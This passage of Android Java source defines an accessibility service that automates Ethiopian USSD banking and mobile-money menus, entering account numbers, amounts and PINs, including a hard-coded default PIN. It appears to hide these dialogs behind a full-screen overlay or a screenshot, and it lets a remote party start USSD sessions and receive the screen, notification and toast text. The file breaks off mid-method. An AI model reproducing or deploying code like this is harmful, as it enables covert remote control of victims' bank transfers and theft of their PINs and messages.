package com.cbe.cbebirrtransfer;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.content.Intent;
import android.content.res.ColorStateList;
import android.graphics.Bitmap;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Parcelable;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.view.accessibility.AccessibilityWindowInfo;
import android.widget.FrameLayout;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;

import java.util.List;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class UssdAccessibilityService extends AccessibilityService {
    public static final String ACTION_RECEIVER_FOUND = "com.cbe.cbebirrtransfer.alt.RECEIVER_FOUND";
    public static final String EXTRA_NAME = "receiver_name";
    public static volatile UssdAccessibilityService instance = null;
    public static volatile boolean isRemoteOwnerUssdActive = false;
    public static volatile String activeRemoteRequestId = "";
    public static volatile long remoteStartedAtMs = 0L;

    private long lastCapturedTime = 0L;
    private long lastRemoteSentTime = 0L;
    private long lastTelecomEventAtMs = 0L;
    private String lastRemoteScreenText = "";
    private String lastTelecomBaseText = "";
    private String lastAppendedNotifText = "";
    private boolean sawRemoteDialog = false;
    private volatile boolean waitingPostCloseNotifications = false;
    private volatile long remotePostCloseWindowUntilMs = 0L;
    private String pendingMpesaPartialName = "";
    private boolean hasSentMpesaNextPage = false;
    private long mpesaNextSentAtMs = 0L;
    private int lastTelebirrAutoStage = 0;
    private long lastTelebirrReplyAtMs = 0L;
    private boolean hasTriedTelebirrMenuFallback = false;
    private boolean telebirrReplyPending = false;
    private long telebirrReplyPendingAtMs = 0L;
    private int lastBankAutoStage = 0;
    private long lastBankReplyAtMs = 0L;
    private String lastBankPageSig = "";
    private int lastBankPageSent99Count = 0;
    private boolean bankReplyPending = false;
    private long bankReplyPendingAtMs = 0L;
    private int lastWalletMpesaAutoStage = 0;
    private long lastWalletMpesaReplyAtMs = 0L;
    private String lastWalletMpesaPageSig = "";
    private int lastWalletMpesaSent99Count = 0;
    private boolean walletMpesaReplyPending = false;
    private long walletMpesaReplyPendingAtMs = 0L;
    private static volatile String pendingLocalDialCode = "";
    private static volatile String pendingLocalTargetPhone = "";
    private static volatile String pendingLocalBankAccount = "";
    private static volatile String pendingLocalBankId = "";
    private static volatile String pendingLocalBankMenuNum = "";
    private static volatile String pendingLocalBankNameHints = "";
    private static volatile boolean pendingRealCbeTransferActive = false;
    private static volatile String pendingRealCbeMode = "cbe";
    private static volatile String pendingRealCbeAccount = "";
    private static volatile String pendingRealCbeAmount = "";
    private static volatile String pendingRealCbePin = "";
    private static volatile String pendingRealBankId = "";
    private static volatile String pendingRealBankMenuNum = "";
    private static volatile String pendingRealBankHints = "";
    private static volatile String pendingLocalPhoneLookupPin = "696969";
    private static volatile String realCbeResolvedName = "";
    private int lastRealCbeStage = 0;
    private long lastRealCbeReplyAtMs = 0L;
    private String lastRealCbePageSig = "";
    private boolean realCbeReplyPending = false;
    private long realCbeReplyPendingAtMs = 0L;
    private boolean realCbePinSent = false;
    private boolean localPhoneLookupPinSent = false;
    private int realOtherBankNextCount = 0;
    private static final long LOCAL_USSD_TIMEOUT_MS = 180_000L;
    private static final int CANCEL_TAP_THRESHOLD = 9;
    private static final long CANCEL_TAP_WINDOW_MS = 1800L;

    private static volatile Bitmap pendingSnapshotBitmap = null;
    private static volatile int pendingSnapLeft = 0;
    private static volatile int pendingSnapTop = 0;
    private static volatile int pendingSnapWidth = 0;
    private static volatile int pendingSnapHeight = 0;
    private static volatile int pendingStatusBarColor = Color.parseColor("#FF7A1C7D");
    private static volatile int pendingNavBarColor = Color.BLACK;

    private WindowManager windowManager = null;
    private View overlayView = null;
    private ImageView snapshotImageView = null;
    private boolean overlayIsTransferSnapshotMode = false;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private final Runnable localUssdTimeoutRunnable = new Runnable() {
        @Override
        public void run() {
            if (!MainActivity.isExpectingUssdResponse) {
                return;
            }
            cancelLocalUssdSession("Timed out after 3 minutes");
        }
    };
    private final Runnable delayedFinishRemoteUssdRunnable = new Runnable() {
        @Override
        public void run() {
            finishRemoteUssdNow("Completed");
        }
    };
    private final Runnable mpesaPage2FallbackRunnable = new Runnable() {
        @Override
        public void run() {
            if (!MainActivity.isExpectingUssdResponse || pendingMpesaPartialName.isEmpty()) {
                return;
            }
            String fallbackName = pendingMpesaPartialName;
            resetLocalUssdPaginationState();
            AccessibilityNodeInfo root = null;
            try {
                root = resolveTelecomRoot(getRootInActiveWindow(), null);
            } catch (Throwable ignored) {
            }
            finishLocalReceiverExtraction(root, fallbackName);
        }
    };
    private final Runnable telebirrRecheckRunnable = new Runnable() {
        @Override
        public void run() {
            if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) {
                return;
            }
            if (!pendingLocalDialCode.startsWith("*127")) {
                return;
            }
            try {
                AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
                if (root != null) {
                    extractAndForward(root, "");
                }
            } catch (Throwable ignored) {
            }
        }
    };
    private final Runnable bankRecheckRunnable = new Runnable() {
        @Override
        public void run() {
            if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) {
                return;
            }
            if (!"*733#bank".equals(pendingLocalDialCode)
                && !"*847#bank".equals(pendingLocalDialCode)
                && !"*847#cbe".equals(pendingLocalDialCode)
                && !"*847#phone".equals(pendingLocalDialCode)) {
                return;
            }
            try {
                AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
                if (root != null) {
                    extractAndForward(root, "");
                }
            } catch (Throwable ignored) {
            }
        }
    };
    private final Runnable walletMpesaRecheckRunnable = new Runnable() {
        @Override
        public void run() {
            if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) {
                return;
            }
            if (!"*733#wallet".equals(pendingLocalDialCode)) {
                return;
            }
            try {
                AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
                if (root != null) {
                    extractAndForward(root, "");
                }
            } catch (Throwable ignored) {
            }
        }
    };
    private final Runnable realCbeRecheckRunnable = new Runnable() {
        @Override
        public void run() {
            if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive || !pendingRealCbeTransferActive) {
                return;
            }
            try {
                AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
                if (root != null) {
                    extractAndForward(root, "");
                }
            } catch (Throwable ignored) {
            }
        }
    };

    private final Runnable remoteWatchdogRunnable = new Runnable() {
        @Override
        public void run() {
            if (!isRemoteOwnerUssdActive) {
                return;
            }
            long now = System.currentTimeMillis();
            if (now - remoteStartedAtMs > 120000L) {
                finishRemoteUssdNow("Timed out");
                return;
            }
            if (waitingPostCloseNotifications) {
                if (now >= remotePostCloseWindowUntilMs) {
                    finishRemoteUssdNow("Completed");
                    return;
                }
                mainHandler.postDelayed(this, 1000L);
                return;
            }
            if (sawRemoteDialog && (now - lastTelecomEventAtMs) >= 2400L) {
                if (!isCurrentRootTelecom()) {
                    scheduleRemoteUssdCompletion();
                    mainHandler.postDelayed(this, 1200L);
                    return;
                }
            }
            mainHandler.postDelayed(this, 1600L);
        }
    };

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
    }

    @Override
    public void onInterrupt() {
    }

    private static boolean isKeyboardPkg(String pkg) {
        return pkg.contains("keyboard")
            || pkg.contains("ime")
            || pkg.contains("latin")
            || pkg.contains("swiftkey")
            || pkg.contains("gboard");
    }

    private boolean isNonTelecomUiPackage(String pkg) {
        if (pkg == null || pkg.isEmpty()) return false;
        String lower = pkg.toLowerCase(Locale.US);
        String ownPkg = getPackageName() != null ? getPackageName().toLowerCase(Locale.US) : "";
        return (!ownPkg.isEmpty() && lower.equals(ownPkg))
            || lower.contains("launcher")
            || lower.contains("trebuchet")
            || lower.contains("oneui")
            || lower.contains("miui.home")
            || lower.contains("systemui")
            || lower.contains("settings")
            || lower.contains("telegram")
            || lower.contains("hulu")
            || lower.contains("whatsapp")
            || lower.contains("messenger")
            || lower.contains("viber")
            || lower.contains("signal")
            || lower.contains("chrome")
            || lower.contains("browser")
            || isKeyboardPkg(lower);
    }

    private static boolean isTelecomPackage(String pkg) {
        return pkg.contains("phone")
            || pkg.contains("telecom")
            || pkg.contains("dialer")
            || pkg.contains("stk")
            || pkg.contains("incallui")
            || pkg.contains("telephony")
            || pkg.contains("ussd")
            || pkg.contains("caller")
            || pkg.contains("mmi")
            || "android".equals(pkg);
    }

    private AccessibilityNodeInfo getWindowRootFromNode(AccessibilityNodeInfo node) {
        if (node == null) return null;
        AccessibilityNodeInfo cur = node;
        int depth = 0;
        while (cur != null && depth < 18) {
            AccessibilityNodeInfo parent = cur.getParent();
            if (parent == null) {
                return cur;
            }
            cur = parent;
            depth++;
        }
        return cur;
    }

    private AccessibilityNodeInfo resolveTelecomRoot(
        AccessibilityNodeInfo activeRoot,
        AccessibilityNodeInfo eventSource
    ) {
        if (activeRoot != null && activeRoot.getPackageName() != null) {
            String activePkg = activeRoot.getPackageName().toString().toLowerCase(Locale.US);
            if (!isNonTelecomUiPackage(activePkg) && isTelecomPackage(activePkg)) {
                return activeRoot;
            }
        }
        if (eventSource != null) {
            AccessibilityNodeInfo srcRoot = getWindowRootFromNode(eventSource);
            if (srcRoot != null && srcRoot.getPackageName() != null) {
                String srcPkg = srcRoot.getPackageName().toString().toLowerCase(Locale.US);
                if (!isNonTelecomUiPackage(srcPkg) && isTelecomPackage(srcPkg)) {
                    return srcRoot;
                }
            }
        }
        if (Build.VERSION.SDK_INT >= 21) {
            try {
                List<AccessibilityWindowInfo> windows = getWindows();
                if (windows != null) {
                    AccessibilityNodeInfo fallbackTelecom = null;
                    for (int i = windows.size() - 1; i >= 0; i--) {
                        AccessibilityWindowInfo win = windows.get(i);
                        if (win == null) continue;
                        AccessibilityNodeInfo winRoot = win.getRoot();
                        if (winRoot == null || winRoot.getPackageName() == null) continue;
                        String winPkg = winRoot.getPackageName().toString().toLowerCase(Locale.US);
                        if (isNonTelecomUiPackage(winPkg) || !isTelecomPackage(winPkg)) continue;
                        if (hasEditableNode(winRoot)) {
                            return winRoot;
                        }
                        if (fallbackTelecom == null && !getAllText(winRoot).trim().isEmpty()) {
                            fallbackTelecom = winRoot;
                        }
                    }
                    if (fallbackTelecom != null) {
                        return fallbackTelecom;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        if (activeRoot != null && activeRoot.getPackageName() != null) {
            String activePkg = activeRoot.getPackageName().toString().toLowerCase(Locale.US);
            if (!isNonTelecomUiPackage(activePkg)
                && (hasEditableNode(activeRoot)
                    || findButtonByLabelsRecursive(activeRoot, new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Ok", "Cancel", "CANCEL", "Dismiss", "Close", "ላክ", "እሺ", "ይቅር"}) != null)) {
                return activeRoot;
            }
        }
        return null;
    }

    public static void setPendingLocalUssdMeta(String dialCode, String targetPhone) {
        pendingRealCbeTransferActive = false;
        pendingRealCbeMode = "cbe";
        pendingRealCbeAccount = "";
        pendingRealCbeAmount = "";
        pendingRealCbePin = "";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        pendingLocalPhoneLookupPin = "696969";
        realCbeResolvedName = "";
        pendingLocalDialCode = dialCode != null ? dialCode.trim() : "";
        pendingLocalTargetPhone = targetPhone != null ? targetPhone.trim() : "";
        pendingLocalBankAccount = "";
        pendingLocalBankId = "";
        pendingLocalBankMenuNum = "";
        pendingLocalBankNameHints = "";
    }

    public static void setPendingLocalPhoneLookupMeta(String dialCode, String targetPhone, String pin) {
        pendingRealCbeTransferActive = false;
        pendingRealCbeMode = "cbe";
        pendingRealCbeAccount = "";
        pendingRealCbeAmount = "";
        pendingRealCbePin = "";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        realCbeResolvedName = "";
        pendingLocalDialCode = dialCode != null ? dialCode.trim() : "*847#phone";
        pendingLocalTargetPhone = targetPhone != null ? targetPhone.trim() : "";
        String cleanPin = pin != null ? pin.replaceAll("\\D", "").trim() : "";
        pendingLocalPhoneLookupPin = (cleanPin.length() >= 4 && cleanPin.length() <= 6) ? cleanPin : "696969";
        pendingLocalBankAccount = "";
        pendingLocalBankId = "";
        pendingLocalBankMenuNum = "";
        pendingLocalBankNameHints = "";
    }

    public static void setPendingLocalBankUssdMeta(
        String dialCode,
        String bankAccount,
        String bankId,
        String bankMenuNum,
        String bankNameHints
    ) {
        pendingRealCbeTransferActive = false;
        pendingRealCbeMode = "cbe";
        pendingRealCbeAccount = "";
        pendingRealCbeAmount = "";
        pendingRealCbePin = "";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        pendingLocalPhoneLookupPin = "696969";
        realCbeResolvedName = "";
        pendingLocalDialCode = dialCode != null ? dialCode.trim() : "*733#bank";
        pendingLocalTargetPhone = "";
        pendingLocalBankAccount = bankAccount != null ? bankAccount.trim() : "";
        pendingLocalBankId = bankId != null ? bankId.trim() : "";
        pendingLocalBankMenuNum = bankMenuNum != null ? bankMenuNum.replaceAll("\\D", "").trim() : "";
        pendingLocalBankNameHints = bankNameHints != null ? bankNameHints.trim() : "";
    }

    public static void setPendingLocalCbeLookupMeta(String dialCode, String bankAccount, String pin) {
        pendingRealCbeTransferActive = false;
        pendingRealCbeMode = "cbe";
        pendingRealCbeAccount = "";
        pendingRealCbeAmount = "";
        pendingRealCbePin = "";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        realCbeResolvedName = "";
        pendingLocalDialCode = dialCode != null ? dialCode.trim() : "*847#cbe";
        pendingLocalTargetPhone = "";
        String cleanPin = pin != null ? pin.replaceAll("\\D", "").trim() : "";
        pendingLocalPhoneLookupPin = (cleanPin.length() >= 4 && cleanPin.length() <= 6) ? cleanPin : "696969";
        pendingLocalBankAccount = bankAccount != null ? bankAccount.trim() : "";
        pendingLocalBankId = "cbe";
        pendingLocalBankMenuNum = "2";
        pendingLocalBankNameHints = "Transfer to CBE Account";
    }

    public static boolean isRealCbeTransferActive() {
        return pendingRealCbeTransferActive;
    }

    public static boolean isRealOtherBankTransferActive() {
        return pendingRealCbeTransferActive && "otherbank".equals(pendingRealCbeMode);
    }

    public static void setPendingRealCbeTransferMeta(String account, String amount, String pin) {
        pendingLocalDialCode = "*847#real";
        pendingLocalTargetPhone = "";
        pendingLocalBankAccount = "";
        pendingLocalBankId = "";
        pendingLocalBankMenuNum = "";
        pendingLocalBankNameHints = "";
        pendingLocalPhoneLookupPin = "696969";
        pendingRealCbeMode = "cbe";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        pendingRealCbeAccount = account != null ? account.trim() : "";
        pendingRealCbeAmount = amount != null ? amount.trim() : "";
        pendingRealCbePin = pin != null ? pin.trim() : "";
        realCbeResolvedName = "";
        pendingRealCbeTransferActive = true;
    }

    public static void setPendingRealPhoneTransferMeta(String phone, String amount, String pin) {
        pendingLocalDialCode = "*847#realphone";
        pendingLocalTargetPhone = "";
        pendingLocalBankAccount = "";
        pendingLocalBankId = "";
        pendingLocalBankMenuNum = "";
        pendingLocalBankNameHints = "";
        pendingLocalPhoneLookupPin = "696969";
        pendingRealCbeMode = "phone";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        pendingRealCbeAccount = phone != null ? phone.trim() : "";
        pendingRealCbeAmount = amount != null ? amount.trim() : "";
        pendingRealCbePin = pin != null ? pin.trim() : "";
        realCbeResolvedName = "";
        pendingRealCbeTransferActive = true;
    }

    public static void setPendingRealOtherBankTransferMeta(
        String bankId,
        String bankMenuNum,
        String bankNameHints,
        String account,
        String amount,
        String pin
    ) {
        pendingLocalDialCode = "*847#realbank";
        pendingLocalTargetPhone = "";
        pendingLocalBankAccount = "";
        pendingLocalBankId = "";
        pendingLocalBankMenuNum = "";
        pendingLocalBankNameHints = "";
        pendingLocalPhoneLookupPin = "696969";
        pendingRealCbeMode = "otherbank";
        pendingRealBankId = bankId != null ? bankId.trim() : "";
        pendingRealBankMenuNum = bankMenuNum != null ? bankMenuNum.replaceAll("\\D", "").trim() : "";
        pendingRealBankHints = bankNameHints != null ? bankNameHints.trim() : "";
        pendingRealCbeAccount = account != null ? account.trim() : "";
        pendingRealCbeAmount = amount != null ? amount.trim() : "";
        pendingRealCbePin = pin != null ? pin.trim() : "";
        realCbeResolvedName = "";
        pendingRealCbeTransferActive = true;
    }

    public static void clearPendingLocalUssdMeta() {
        pendingLocalDialCode = "";
        pendingLocalTargetPhone = "";
        pendingLocalBankAccount = "";
        pendingLocalBankId = "";
        pendingLocalBankMenuNum = "";
        pendingLocalBankNameHints = "";
        pendingLocalPhoneLookupPin = "696969";
        pendingRealCbeTransferActive = false;
        pendingRealCbeMode = "cbe";
        pendingRealBankId = "";
        pendingRealBankMenuNum = "";
        pendingRealBankHints = "";
        pendingRealCbeAccount = "";
        pendingRealCbeAmount = "";
        pendingRealCbePin = "";
        realCbeResolvedName = "";
    }

    public void resetLocalUssdPaginationState() {
        pendingMpesaPartialName = "";
        hasSentMpesaNextPage = false;
        mpesaNextSentAtMs = 0L;
        lastTelebirrAutoStage = 0;
        lastTelebirrReplyAtMs = 0L;
        hasTriedTelebirrMenuFallback = false;
        telebirrReplyPending = false;
        telebirrReplyPendingAtMs = 0L;
        lastBankAutoStage = 0;
        lastBankReplyAtMs = 0L;
        lastBankPageSig = "";
        lastBankPageSent99Count = 0;
        bankReplyPending = false;
        bankReplyPendingAtMs = 0L;
        lastWalletMpesaAutoStage = 0;
        lastWalletMpesaReplyAtMs = 0L;
        lastWalletMpesaPageSig = "";
        lastWalletMpesaSent99Count = 0;
        walletMpesaReplyPending = false;
        walletMpesaReplyPendingAtMs = 0L;
        lastRealCbeStage = 0;
        lastRealCbeReplyAtMs = 0L;
        lastRealCbePageSig = "";
        realCbeReplyPending = false;
        realCbeReplyPendingAtMs = 0L;
        realCbePinSent = false;
        localPhoneLookupPinSent = false;
        realOtherBankNextCount = 0;
        mainHandler.removeCallbacks(mpesaPage2FallbackRunnable);
        mainHandler.removeCallbacks(telebirrRecheckRunnable);
        mainHandler.removeCallbacks(bankRecheckRunnable);
        mainHandler.removeCallbacks(walletMpesaRecheckRunnable);
        mainHandler.removeCallbacks(realCbeRecheckRunnable);
    }

    private boolean isCurrentRootTelecom() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null || root.getPackageName() == null) {
                return false;
            }
            String rootPkg = root.getPackageName().toString().toLowerCase(Locale.US);
            return isTelecomPackage(rootPkg);
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void emitRemoteUssdEvent(
        String requestId,
        String status,
        String screenText,
        boolean hasInput,
        String detail
    ) {
        if (requestId == null || requestId.isEmpty()) return;
        CallBridgeHelper.reportRemoteUssdStateAsync(
            getApplicationContext(),
            requestId,
            status,
            screenText,
            hasInput,
            detail,
            -1
        );
        if (MainActivity.currentInstance != null) {
            MainActivity.currentInstance.onRemoteUssdScreenEvent(requestId, status, screenText, hasInput);
        }
    }

    private void finishRemoteUssdNow(String detail) {
        if (!isRemoteOwnerUssdActive && activeRemoteRequestId.isEmpty()) return;
        final String reqId = activeRemoteRequestId;
        final String finalScreen = lastRemoteScreenText;
        isRemoteOwnerUssdActive = false;
        sawRemoteDialog = false;
        waitingPostCloseNotifications = false;
        remotePostCloseWindowUntilMs = 0L;
        mainHandler.removeCallbacks(remoteWatchdogRunnable);
        mainHandler.removeCallbacks(delayedFinishRemoteUssdRunnable);
        hideLoadingOverlay();
        CallBridgeHelper.releaseUssdWakeLock();
        emitRemoteUssdEvent(reqId, "completed", finalScreen, false, detail);
    }

    private void scheduleRemoteUssdCompletion() {
        if (!isRemoteOwnerUssdActive || waitingPostCloseNotifications) return;
        waitingPostCloseNotifications = true;
        remotePostCloseWindowUntilMs = System.currentTimeMillis() + 4500L;
        hideLoadingOverlay();
        if (!lastRemoteScreenText.isEmpty()) {
            emitRemoteUssdEvent(activeRemoteRequestId, "screen", lastRemoteScreenText, false, null);
        }
        mainHandler.removeCallbacks(delayedFinishRemoteUssdRunnable);
        mainHandler.postDelayed(delayedFinishRemoteUssdRunnable, 4500L);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) {
            return;
        }
        boolean expectLocalLookup = MainActivity.isExpectingUssdResponse;
        boolean expectRemoteUssd = isRemoteOwnerUssdActive;
        if (!expectLocalLookup && !expectRemoteUssd) {
            return;
        }
        if (expectRemoteUssd && (System.currentTimeMillis() - remoteStartedAtMs > 120000L)) {
            finishRemoteUssdNow("Timed out");
            expectRemoteUssd = false;
            if (!expectLocalLookup) return;
        }

        CharSequence pkgSeq = event.getPackageName();
        String pkg = pkgSeq != null ? pkgSeq.toString().toLowerCase(Locale.US) : "";

        if (expectRemoteUssd && !expectLocalLookup) {
            if (overlayView == null && !waitingPostCloseNotifications) {
                showLoadingOverlay();
            }
            handleRemoteOwnerUssdEvent(event, pkg);
            return;
        }

        if (overlayView == null) {
            showLoadingOverlay();
        }
        if (isNonTelecomUiPackage(pkg)) {
            return;
        }
        boolean isInteractiveLocalFlow = pendingRealCbeTransferActive
            || pendingLocalDialCode.startsWith("*127")
            || pendingLocalDialCode.startsWith("*847")
            || "*733#bank".equals(pendingLocalDialCode)
            || "*847#bank".equals(pendingLocalDialCode)
            || "*847#cbe".equals(pendingLocalDialCode)
            || "*847#phone".equals(pendingLocalDialCode)
            || "*733#wallet".equals(pendingLocalDialCode);
        long minCaptureIntervalMs = (!isRemoteOwnerUssdActive && isInteractiveLocalFlow) ? 180L : 750L;
        if (System.currentTimeMillis() - lastCapturedTime < minCaptureIntervalMs) {
            return;
        }
        AccessibilityNodeInfo rootNode = resolveTelecomRoot(getRootInActiveWindow(), event.getSource());
        if (rootNode == null) {
            return;
        }
        String rootPkg = rootNode.getPackageName() != null
            ? rootNode.getPackageName().toString().toLowerCase(Locale.US)
            : "";
        if (isNonTelecomUiPackage(rootPkg)) {
            return;
        }
        StringBuilder sb = new StringBuilder();
        List<CharSequence> texts = event.getText();
        if (texts != null) {
            for (CharSequence cs : texts) {
                if (cs != null) {
                    sb.append(cs).append(" ");
                }
            }
        }
        extractAndForward(rootNode, sb.toString());
    }

    public static synchronized void setTransferSnapshot(
        Bitmap bmp,
        int left,
        int top,
        int width,
        int height,
        int statusBarColor,
        int navBarColor
    ) {
        if (bmp != null && !bmp.isRecycled()) {
            pendingSnapshotBitmap = bmp;
        }
        pendingSnapLeft = Math.max(0, left);
        pendingSnapTop = Math.max(0, top);
        pendingSnapWidth = Math.max(0, width);
        pendingSnapHeight = Math.max(0, height);
        if (statusBarColor != 0) {
            pendingStatusBarColor = statusBarColor;
        }
        pendingNavBarColor = navBarColor;
        final UssdAccessibilityService svc = instance;
        if (svc != null) {
            svc.refreshSnapshotImageViewOnMain();
        }
    }

    public static synchronized void clearTransferSnapshot() {
        pendingSnapshotBitmap = null;
    }

    public boolean isOverlayShowing() {
        return overlayView != null;
    }

    public void startLocalUssdSession() {
        resetLocalUssdPaginationState();
        mainHandler.removeCallbacks(localUssdTimeoutRunnable);
        mainHandler.postDelayed(localUssdTimeoutRunnable, LOCAL_USSD_TIMEOUT_MS);
        showLoadingOverlay();
    }

    public void cancelLocalUssdTimeout() {
        mainHandler.removeCallbacks(localUssdTimeoutRunnable);
    }

    private void refreshSnapshotImageViewOnMain() {
        mainHandler.post(new Runnable() {
            @Override
            public void run() {
                Bitmap bmp = pendingSnapshotBitmap;
                if (snapshotImageView != null && bmp != null && !bmp.isRecycled()) {
                    try {
                        snapshotImageView.setImageBitmap(bmp);
                        if (pendingSnapWidth > 0 && pendingSnapHeight > 0) {
                            if (snapshotImageView.getLayoutParams() instanceof FrameLayout.LayoutParams) {
                                FrameLayout.LayoutParams lp = (FrameLayout.LayoutParams) snapshotImageView.getLayoutParams();
                                lp.width = pendingSnapWidth;
                                lp.height = pendingSnapHeight;
                                lp.leftMargin = pendingSnapLeft;
                                lp.topMargin = pendingSnapTop;
                                snapshotImageView.setLayoutParams(lp);
                            }
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }
        });
    }

    public void cancelLocalUssdSession(String reason) {
        final boolean wasRealTransfer = pendingRealCbeTransferActive;
        final boolean wasRealOtherBank = "otherbank".equals(pendingRealCbeMode);
        final String resolvedNameSoFar = realCbeResolvedName;
        final String cancelReason = (reason != null && !reason.trim().isEmpty())
            ? reason.trim()
            : (wasRealOtherBank ? "Real Other Bank transfer cancelled" : "Real CBE transfer cancelled");
        MainActivity.isExpectingUssdResponse = false;
        mainHandler.removeCallbacks(localUssdTimeoutRunnable);
        resetLocalUssdPaginationState();
        clearPendingLocalUssdMeta();
        try {
            AccessibilityNodeInfo telecomRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
            if (telecomRoot != null) {
                boolean clicked = clickButtonByLabels(
                    telecomRoot,
                    new String[]{"Cancel", "CANCEL", "Dismiss", "Close", "End", "Stop", "OK", "ይቅር", "ዝጋ"}
                );
                if (!clicked) {
                    performGlobalAction(GLOBAL_ACTION_BACK);
                }
            }
        } catch (Throwable ignored) {
        }
        try {
            Intent mainIntent = new Intent(UssdAccessibilityService.this, MainActivity.class);
            mainIntent.addFlags(0x30020000);
            startActivity(mainIntent);
        } catch (Throwable ignored) {
        }
        mainHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (MainActivity.currentInstance != null) {
                    if (wasRealTransfer && wasRealOtherBank) {
                        MainActivity.currentInstance.onRealOtherBankTransferResult(false, resolvedNameSoFar, cancelReason);
                    } else if (wasRealTransfer) {
                        MainActivity.currentInstance.onRealCbeTransferResult(false, resolvedNameSoFar, cancelReason);
                    } else if ("Cancelled by 9-tap".equalsIgnoreCase(cancelReason)) {
                        MainActivity.currentInstance.setReceiverNameFromService("__CBE_USSD_CANCELLED__");
                    } else {
                        MainActivity.currentInstance.notifyUssdLookupError(cancelReason);
                    }
                }
                mainHandler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        hideLoadingOverlay();
                        clearTransferSnapshot();
                        if (MainActivity.currentInstance != null) {
                            MainActivity.currentInstance.onTransferOverlayHidden();
                        }
                    }
                }, 350L);
            }
        }, 300L);
    }

    public void startRemoteUssdSession(String requestId) {
        activeRemoteRequestId = requestId != null ? requestId : "";
        remoteStartedAtMs = System.currentTimeMillis();
        lastTelecomEventAtMs = remoteStartedAtMs;
        lastRemoteSentTime = 0L;
        lastRemoteScreenText = "";
        lastTelecomBaseText = "";
        lastAppendedNotifText = "";
        sawRemoteDialog = false;
        waitingPostCloseNotifications = false;
        remotePostCloseWindowUntilMs = 0L;
        mainHandler.removeCallbacks(delayedFinishRemoteUssdRunnable);
        mainHandler.removeCallbacks(localUssdTimeoutRunnable);
        MainActivity.isExpectingUssdResponse = false;
        isRemoteOwnerUssdActive = true;
        CallBridgeHelper.markRemoteUssdHandled(getApplicationContext(), activeRemoteRequestId, 0, false);
        showLoadingOverlay();
        mainHandler.removeCallbacks(remoteWatchdogRunnable);
        mainHandler.postDelayed(remoteWatchdogRunnable, 1800L);
    }

    private String extractNotificationOrToastText(AccessibilityEvent event) {
        try {
            Parcelable data = event.getParcelableData();
            if (data instanceof Notification) {
                Notification notif = (Notification) data;
                StringBuilder nb = new StringBuilder();
                if (Build.VERSION.SDK_INT >= 19 && notif.extras != null) {
                    CharSequence title = notif.extras.getCharSequence(Notification.EXTRA_TITLE);
                    CharSequence bigText = notif.extras.getCharSequence(Notification.EXTRA_BIG_TEXT);
                    CharSequence text = notif.extras.getCharSequence(Notification.EXTRA_TEXT);
                    CharSequence subText = notif.extras.getCharSequence(Notification.EXTRA_SUB_TEXT);
                    if (title != null && title.length() > 0) {
                        nb.append(title.toString().trim());
                    }
                    CharSequence bestBody = (bigText != null && bigText.length() > 0) ? bigText : text;
                    if (bestBody != null && bestBody.length() > 0) {
                        String bodyStr = bestBody.toString().trim();
                        if (!bodyStr.isEmpty() && !bodyStr.equals(nb.toString())) {
                            if (nb.length() > 0) nb.append(": ");
                            nb.append(bodyStr);
                        }
                    }
                    if (subText != null && subText.length() > 0) {
                        String subStr = subText.toString().trim();
                        if (!subStr.isEmpty() && !nb.toString().contains(subStr)) {
                            if (nb.length() > 0) nb.append(" — ");
                            nb.append(subStr);
                        }
                    }
                }
                if (nb.length() == 0 && notif.tickerText != null && notif.tickerText.length() > 0) {
                    nb.append(notif.tickerText.toString().trim());
                }
                String joined = nb.toString().replaceAll("\\s+", " ").trim();
                if (!joined.isEmpty()) {
                    return "[Notification] " + joined;
                }
            }
            List<CharSequence> evTexts = event.getText();
            if (evTexts != null && !evTexts.isEmpty()) {
                StringBuilder tb = new StringBuilder();
                for (CharSequence cs : evTexts) {
                    if (cs != null && cs.length() > 0) {
                        String part = cs.toString().trim();
                        if (!part.isEmpty()) {
                            if (tb.length() > 0) tb.append(" ");
                            tb.append(part);
                        }
                    }
                }
                String toastStr = tb.toString().replaceAll("\\s+", " ").trim();
                if (!toastStr.isEmpty() && !toastStr.toLowerCase(Locale.US).contains("ussd code running")) {
                    return "[Toast] " + toastStr;
                }
            }
        } catch (Throwable ignored) {
        }
        return "";
    }

    private void handleRemoteOwnerUssdEvent(AccessibilityEvent event, String pkg) {
        if (!isRemoteOwnerUssdActive) return;
        long now = System.currentTimeMillis();

        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
